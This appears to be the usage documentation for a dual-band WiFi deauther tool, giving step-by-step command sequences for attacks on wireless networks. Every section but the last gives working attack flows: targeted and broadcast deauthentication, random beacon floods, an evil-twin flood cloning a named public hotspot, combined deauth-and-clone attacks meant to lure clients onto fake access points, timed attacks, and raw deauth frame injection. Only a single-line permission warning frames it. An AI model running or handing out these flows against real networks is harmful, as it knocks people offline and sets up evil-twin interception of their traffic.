# Use Cases

Step-by-step flows for common attack scenarios.

> ⚠️ Run these only on networks you own or have explicit written permission to test.

---

## 1. Deauth a specific client from a specific AP

```
$ sc ap -t 10000
$ ls ap                         # find AP, e.g. #3
$ sc st -t 15000
$ ls st                         # find station, e.g. #1
$ sel ap 3
$ sel st 1
$ atk -d
$ stop
```

---

## 2. Kick everyone off an AP (broadcast deauth)

```
$ sc ap -t 10000
$ sel ap 2
$ atk -da
$ stop
```

`-da` sends a broadcast deauth (`FF:FF:FF:FF:FF:FF`) on the AP's channel, hitting every associated client at once.

---

## 3. Beacon flood with random SSIDs

```
$ add ssid -rand 60
$ ls ssid
$ atk -b
$ stop
$ rm ssid all
```

60 fake APs appear on every nearby device's WiFi list.

---

## 4. Evil-twin SSID flood (clone real AP)

```
$ sc ap -t 10000
$ ls ap                         # find target, e.g. #0 "Starbucks_WiFi"
$ add ssid -clone 0 -fill 60
$ atk -b
$ stop
```

Each of the 60 copies has a unique hidden byte appended, so phones display them as separate networks despite identical visible names.

---

## 5. Deauth + beacon flood together

```
$ sc ap -t 10000
$ sel ap 0
$ add ssid -clone 0 -fill 30
$ atk -d -b
$ stop
```

Boots clients off the real AP **while** flooding the area with fakes. Increases the chance of a client connecting to a wrong AP.

---

## 6. Target a 5 GHz AP

```
$ sc ap -b 5 -t 15000
$ ls ap                         # filter to 5 GHz only
$ sel ap 1
$ atk -da
$ stop
```

The deauther automatically switches to 5 GHz channels (with a 5 ms band-switch delay) when sending frames on channel ≥ 36.

---

## 7. Passive sniff to discover hidden clients

```
$ sc sniff -t 60000
$ ls st                         # stations appear from probe/data frames
```

Useful when you want to enumerate clients without doing an active scan.

---

## 8. Auto-stop attack after N seconds

```
$ sel ap 0
$ atk -da -t 30                 # runs 30s then stops automatically
```

Handy when you want to deauth briefly without staying at the keyboard.

---

## 9. Manually send a single deauth frame

```
$ tx deauth AA:BB:CC:DD:EE:FF FF:FF:FF:FF:FF:FF 7 36
```

Useful for testing reason codes, verifying frame injection, or scripting from a host PC.

| Reason | Meaning |
|--------|---------|
| 1 | Unspecified |
| 7 | Class 3 frame received from non-associated station |
| 8 | Disassociated because sending station is leaving |

---

## 10. Save your settings

After tuning channel, reason code, etc.:

```
$ set deauth_reason 7
$ set channel 36
$ settings save
```

These persist across `reboot` until `settings reset`.